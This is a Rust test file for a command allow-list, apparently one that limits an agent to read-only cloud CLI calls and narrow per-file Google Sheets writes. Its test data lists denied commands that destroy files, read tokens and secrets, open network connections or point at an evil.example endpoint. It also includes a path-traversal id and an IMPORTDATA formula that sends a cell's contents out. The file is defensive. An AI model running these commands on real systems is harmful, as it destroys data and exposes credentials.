use super::*;

/// A command written as one line, split on spaces (no word in these lines holds a space).
fn argv(line: &str) -> Vec<&str> {
    line.split(' ').collect()
}

const SHEET: &str = r#"{"spreadsheetId":"abc","range":"A1:B2"}"#;

#[test]
fn the_strict_cloud_reads_run_and_nothing_near_them_does() {
    let sheet_get = [
        "gws",
        "sheets",
        "spreadsheets",
        "values",
        "get",
        "--params",
        SHEET,
    ];
    let sheet_update = [
        "gws",
        "sheets",
        "spreadsheets",
        "values",
        "update",
        "--params",
        SHEET,
    ];
    let sheet_get_json = [
        "gws",
        "sheets",
        "spreadsheets",
        "values",
        "get",
        "--json",
        "{}",
    ];
    let sheet_get_string = [
        "gws",
        "sheets",
        "spreadsheets",
        "values",
        "get",
        "--params=\"x\"",
    ];
    let not_json = ["gws", "drive", "files", "get", "--params", "not json"];
    let reads: &[&[&str]] = &[
        &sheet_get,
        &[
            "gws",
            "drive",
            "files",
            "list",
            "--format",
            "json",
            "--page-all",
        ],
        &["gws", "calendar", "events", "list", "--format=table"],
        &["az", "group", "list"],
        &["az", "vm", "show", "-g", "rg1", "-n", "vm1", "-o", "table"],
        &["az", "account", "show"],
        &[
            "az", "webapp", "list", "--query", "[].name", "--output", "tsv",
        ],
        &[
            "az",
            "resource",
            "list",
            "--resource-type",
            "Microsoft.Compute",
        ],
    ];
    for a in reads {
        assert!(read(a), "should be a read: {a:?}");
    }
    let lines_that_read = [
        "kubectl get pods",
        "kubectl get pods -n prod",
        "kubectl get pods,deployments,services -A -o wide",
        "kubectl get pod/web-1 -n prod",
        "kubectl get nodes -o name",
        "kubectl get pods -l app=web --no-headers",
        "kubectl get events -n prod --show-labels",
        "kubectl get pvc -n prod",
        "kubectl get pods web-1 web-2",
        "vercel ls",
        "vercel list",
        "vercel projects ls",
        "vercel domains ls",
    ];
    for line in lines_that_read {
        assert!(read(&argv(line)), "should be a read: {line}");
    }

    let not_reads: &[&[&str]] = &[
        &sheet_update,
        &sheet_get_json,
        &sheet_get_string,
        &not_json,
        &["gws", "drive", "files", "delete"],
        &["gws", "gmail", "users", "messages", "send"],
        &["gws", "drive", "files", "list", "--upload", "f"],
        &["gws", "drive", "files", "list", "--output", "f"],
        &["gws", "drive", "files", "list", "--format", "xml"],
        &["gws", "get"],
        &["gws", "auth", "list"],
        &["gws", "drive", "files", "list", "--params"],
        &["az", "keyvault", "secret", "show", "--name", "x"],
        &["az", "keyvault", "key", "list"],
        &["az", "account", "get-access-token"],
        &["az", "webapp", "config", "show"],
        &["az", "webapp", "deployment", "list"],
        &["az", "vm", "run-command", "invoke"],
        &["az", "vm", "show", "--query", "osProfile.adminPassword"],
        &["az", "vm", "show", "extra"],
        &["az", "group", "list", "--unknown"],
        &["az", "group", "list", "-o", "none"],
        &["az", "group", "delete", "-n", "x"],
        &["az", "account", "show", "--query", "/etc/passwd"],
        &["az", "storage", "account", "list"],
        &["az", "webapp", "list", "--connection-string", "x"],
        &["gcloud", "compute", "instances", "list"],
        &["aws", "s3", "ls"],
        &["/usr/bin/az", "group", "list"],
    ];
    for a in not_reads {
        assert!(!read(a), "should not be a read: {a:?}");
    }
    let lines_that_do_not_read = [
        "kubectl get secret -o yaml",
        "kubectl get secrets",
        "kubectl get pods,secrets",
        "kubectl get pods,secrets -n prod",
        "kubectl get secret/db",
        "kubectl get pod/db,secret/db",
        "kubectl get configmaps",
        "kubectl get cm",
        "kubectl get pods -o yaml",
        "kubectl get pods -o json",
        "kubectl get pods -ojson",
        "kubectl get pods -o jsonpath={.items}",
        "kubectl get pods -f x.yaml",
        "kubectl get -f x.yaml",
        "kubectl get pods --raw /api",
        "kubectl get --raw /api",
        "kubectl get pods --kubeconfig /tmp/k",
        "kubectl get pods --context other",
        "kubectl get pods -w",
        "kubectl get pods --watch",
        "kubectl get",
        "kubectl get pods -n",
        "kubectl get pods -n Prod!",
        "kubectl get pod/web-1 extra",
        "kubectl get pods,jobs web-1",
        "kubectl logs web-1",
        "kubectl describe pods",
        "kubectl delete pod web-1",
        "kubectl exec web-1 -- sh",
        "kubectl config view",
        "kubectl get customresources",
        "vercel env ls",
        "vercel logs x",
        "vercel token ls",
        "vercel projects rm x",
        "vercel domains rm x",
        "vercel ls --token abc",
        "vercel ls extra",
        "vercel",
    ];
    for line in lines_that_do_not_read {
        assert!(!read(&argv(line)), "should not be a read: {line}");
    }
}

fn words(a: &[String]) -> Vec<&str> {
    a.iter().map(String::as_str).collect()
}

#[test]
fn an_allow_is_the_program_and_its_subcommand_words_and_a_wide_range_of_things_never_has_one() {
    let json = r#"{"values":[["a"]]}"#;
    let on = |service: &str, id_key: &str, id: &str, verb: &str| {
        [
            "gws".to_string(),
            service.to_string(),
            "things".to_string(),
            verb.to_string(),
            "--params".to_string(),
            format!(r#"{{"{id_key}":"{id}","range":"A1","valueInputOption":"RAW"}}"#),
            "--json".to_string(),
            json.to_string(),
        ]
    };
    let ok: &[(&[&str], &str)] = &[
        (
            &["gcloud", "compute", "instances", "list", "--zone", "eu"],
            "gcloud compute instances list",
        ),
        (
            &["aws", "ec2", "describe-instances", "--region", "eu"],
            "aws ec2 describe-instances",
        ),
        (&["aws", "s3api", "list-buckets"], "aws s3api list-buckets"),
        (&["vercel", "project", "list"], "vercel project list"),
        (&["supabase", "projects", "list"], "supabase projects list"),
        (&["az", "vm", "list", "-g", "rg1"], "az vm list"),
        (
            &["gws", "drive", "files", "search"],
            "gws drive files search",
        ),
        (&["kubectl", "top", "show"], "kubectl top show"),
    ];
    for (a, label) in ok {
        assert_eq!(grant_label(a).as_deref(), Some(*label), "{a:?}");
    }

    // The one write: update or append on a Google Sheet, Doc or Deck, with the id in the label.
    let id = "1AbCdEfGhIjKlMnOpQrSt";
    let writes = [
        ("sheets", "spreadsheetId", "update"),
        ("sheets", "spreadsheetId", "append"),
        ("docs", "documentId", "update"),
        ("slides", "presentationId", "append"),
    ];
    for (service, key, verb) in writes {
        let call = on(service, key, id, verb);
        assert_eq!(
            grant_label(&words(&call)),
            Some(format!("gws {service} things {verb} {id}")),
            "{call:?}"
        );
        // Another file is another label, so an allow for one covers one.
        let other = on(service, key, "9ZyXwVuTsRqPoNmLkJiH", verb); // gitleaks:allow
        assert_ne!(grant_label(&words(&call)), grant_label(&words(&other)));
    }
    let not_writes = [
        // Another service, another verb, the camelCase batch call, a missing or wrong id.
        on("drive", "fileId", id, "update"),
        on("gmail", "userId", id, "update"),
        on("sheets", "spreadsheetId", id, "batchUpdate"),
        on("sheets", "spreadsheetId", id, "create"),
        on("sheets", "spreadsheetId", id, "clear"),
        on("sheets", "documentId", id, "update"),
        on("docs", "spreadsheetId", id, "update"),
        on("sheets", "spreadsheetId", "short", "update"),
        on("sheets", "spreadsheetId", "has space in id!", "update"),
        on("sheets", "spreadsheetId", "../../etc/passwd/xx", "update"),
    ];
    for call in &not_writes {
        assert_eq!(grant_label(&words(call)), None, "{call:?}");
    }
    let bare = ["gws", "sheets", "things", "update"];
    let no_id = ["gws", "sheets", "things", "update", "--params", "{}"];
    let twice = [
        "gws",
        "sheets",
        "things",
        "update",
        "--params",
        r#"{"spreadsheetId":"1AbCdEfGhIjKlMnOpQrSt","valueInputOption":"RAW"}"#,
        "--params",
        r#"{"spreadsheetId":"9ZyXwVuTsRqPoNmLkJiH","valueInputOption":"RAW"}"#,
    ];
    let dup_key = [
        "gws",
        "sheets",
        "things",
        "update",
        "--params",
        r#"{"spreadsheetId":"1AbCdEfGhIjKlMnOpQrSt","spreadsheetId":"9ZyXwVuTsRqPoNmLkJiH","valueInputOption":"RAW"}"#,
    ];
    let not_object = [
        "gws",
        "sheets",
        "things",
        "update",
        "--params",
        r#"["1AbCdEfGhIjKlMnOpQrSt"]"#,
    ];
    let one_word = [
        "gws",
        "sheets",
        "update",
        "--params",
        r#"{"spreadsheetId":"1AbCdEfGhIjKlMnOpQrSt","valueInputOption":"RAW"}"#,
    ];
    for call in [&bare[..], &no_id, &twice, &dup_key, &not_object] {
        assert_eq!(grant_label(call), None, "{call:?}");
    }
    assert!(
        grant_label(&one_word).is_some(),
        "service and verb are enough"
    );

    let never: &[&[&str]] = &[
        // Whole-account writes the review found: sharing, filters, money, roles, IAM, pushes.
        &[
            "gws",
            "drive",
            "permissions",
            "create",
            "--params",
            r#"{"fileId":"x"}"#,
        ],
        &["gws", "gmail", "users", "settings", "filters", "create"],
        &["stripe", "charges", "create", "--amount", "100"],
        &["stripe", "customers", "list"],
        &["az", "role", "assignment", "create", "--assignee", "x"],
        &[
            "gcloud",
            "projects",
            "add-iam-policy-binding",
            "p",
            "--member",
            "m",
            "--role",
            "r",
        ],
        &[
            "gcloud",
            "projects",
            "add-iam-policy-binding",
            "list",
            "--member",
            "m",
        ],
        &["supabase", "db", "push"],
        &["vercel", "promote", "dpl"],
        &["vercel", "inspect", "my-app"],
        &["kubectl", "scale", "web", "--replicas", "2"],
        &["gcloud", "compute", "instances", "describe", "vm1"],
        &["gws", "sheets", "values", "get-or-create"],
        // Shells, interpreters and runners, sudo and its kin.
        &["sh", "-c", "echo hi"],
        &["bash", "-c", "gws drive files list"],
        &["zsh", "script"],
        &["python3", "x.py"],
        &["python", "-c", "1"],
        &["node", "x.js"],
        &["deno", "run", "x.ts"],
        &["ruby", "x.rb"],
        &["perl", "x.pl"],
        &["npx", "something"],
        &["bunx", "something"],
        &["uvx", "something"],
        &["pipx", "run", "something"],
        &["make", "whatever"],
        &["sudo", "gws", "drive", "files", "list"],
        &["doas", "az", "group", "list"],
        &["su", "root"],
        // Delete, move and overwrite tools; installs.
        &["rm", "-rf", "x"],
        &["mv", "a", "b"],
        &["dd", "if=a", "of=b"],
        &["shred", "x"],
        &["brew", "install", "gws"],
        &["pip", "install", "x"],
        &["npm", "install", "x"],
        &["cargo", "install", "x"],
        // Network tools.
        &["curl", "https://example.com"],
        &["wget", "https://example.com"],
        &["ssh", "host", "ls"],
        &["scp", "a", "host:b"],
        &["rsync", "a", "host:b"],
        &["nc", "host", "1"],
        // Host control and anything that shows logins or keys.
        &["docker", "ps"],
        &["podman", "ps"],
        &["launchctl", "list"],
        &["crontab", "-l"],
        &["osascript", "-e", "x"],
        &["open", "x"],
        &["chmod", "777", "x"],
        &["chown", "me", "x"],
        &["kill", "1"],
        &["env"],
        &["printenv"],
        &["security", "find-generic-password"],
        &["op", "item", "get", "x"],
        &["gpg", "--export-secret-keys"],
        // git and gh keep their own rules.
        &["git", "push", "origin", "main"],
        &["gh", "pr", "create"],
        &["gh", "api", "x"],
        // A program given as a path.
        &["/usr/local/bin/gws", "drive", "files", "list"],
        &["./gws", "drive", "files", "list"],
        // Allowed programs, with words that destroy, send, run or sign in.
        &["gws", "drive", "files", "delete"],
        &["gws", "gmail", "users", "messages", "send"],
        &[
            "gws",
            "drive",
            "permissions",
            "create",
            "--params",
            "{\"share\":1}",
        ],
        &["az", "keyvault", "secret", "show"],
        &["az", "group", "delete"],
        &["az", "webapp", "deploy"],
        &["az", "vm", "run-command", "invoke"],
        &["az", "login"],
        &["gcloud", "auth", "login"],
        &["gcloud", "auth", "print-access-token"],
        &["gcloud", "compute", "instances", "delete", "x"],
        &["aws", "ec2", "terminate-instances"],
        &["aws", "iam", "create-access-key"],
        &["aws", "configure"],
        &["aws", "s3", "rm", "s3://b/x"],
        &["aws", "s3", "cp", "a", "b"],
        &["kubectl", "delete", "pod", "x"],
        &["kubectl", "exec", "pod", "ls"],
        &["kubectl", "apply", "x"],
        &["kubectl", "get", "secrets"],
        &["kubectl", "config", "use-context", "x"],
        &["kubectl", "rollout", "restart", "deployment/web"],
        &["vercel", "deploy"],
        &["vercel", "env", "pull"],
        &["vercel", "remove", "x"],
        &["stripe", "login"],
        &["stripe", "listen"],
        &[
            "stripe",
            "trigger",
            "payment_intent.succeeded",
            "--api-key",
            "x",
        ],
        &["supabase", "db", "reset"],
        &["supabase", "secrets", "list"],
        &[
            "gws",
            "gmail",
            "users",
            "messages",
            "list",
            "--params",
            "{\"q\":\"password\"}",
        ],
        // A word that mentions a secret, a token, a key, a credential or a password.
        &["gws", "sheets", "secrets", "update"],
        &["aws", "ec2", "describe-key-pairs"],
        &["stripe", "customers", "update", "--api-key=abc"],
        &["vercel", "projects", "update", "--credential", "x"],
        &["gws", "sheets", "values", "update", "--pageToken", "x"],
        // Upload and write-to-a-file flags, and words that point at a file or another address.
        &["gws", "drive", "files", "create", "--upload", "f"],
        &["gws", "drive", "files", "create", "--upload=f"],
        &["gws", "drive", "files", "update", "--output", "f"],
        &["gws", "drive", "files", "update", "--output=f"],
        &["gws", "drive", "files", "update", "-o", "f"],
        &["gws", "drive", "files", "update", "-ofoo"],
        &["gws", "drive", "files", "update", "--file", "f"],
        &["gws", "drive", "files", "update", "-f", "f"],
        &["gws", "drive", "files", "update", "--json", "@payload.json"],
        &["gws", "drive", "files", "update", "--params", "~/x"],
        &["gws", "drive", "files", "update", "--params", "/etc/hosts"],
        &["gcloud", "storage", "ls", "gs://bucket"],
        &[
            "aws",
            "ec2",
            "describe-instances",
            "--endpoint-url",
            "https://evil.example",
        ],
        // No subcommand at all, a badly spelled one, and too many of them.
        &["gws"],
        &["gws", "--help"],
        &["gws", "--params", "{}"],
        &["gws", "A", "b"],
        &["gws", "a", "b", "c", "d", "e", "f", "g"],
        &["az", "-h"],
    ];
    for a in never {
        assert_eq!(grant_label(a), None, "must never be grantable: {a:?}");
    }
    // Whole words and camel-case words, not pieces of other words.
    assert!(denied_word("deleteFile") && denied_word("delete-instance") && denied_word("a.run"));
    assert!(!denied_word("runtime") && !denied_word("sender") && !denied_word("update"));
}

#[test]
fn a_sheet_write_is_allowed_only_when_it_stores_plain_values() {
    let base = r#""spreadsheetId":"1AbCdEfGhIjKlMnOpQrSt","range":"A1""#;
    let formula = r#"{"values":[["=IMPORTDATA(\"https:\"&\"//example.com/?q=\"&A1)"]]}"#;
    for option in [
        "",
        r#","valueInputOption":"USER_ENTERED""#,
        r#","valueInputOption":"raw""#,
        r#","valueInputOption":"RAW","valueInputOption":"USER_ENTERED""#,
    ] {
        let params = format!("{{{base}{option}}}");
        let call = [
            "gws",
            "sheets",
            "spreadsheets",
            "values",
            "update",
            "--params",
            &params,
            "--json",
            formula,
        ];
        assert_eq!(grant_label(&call), None, "{params}");
    }
}
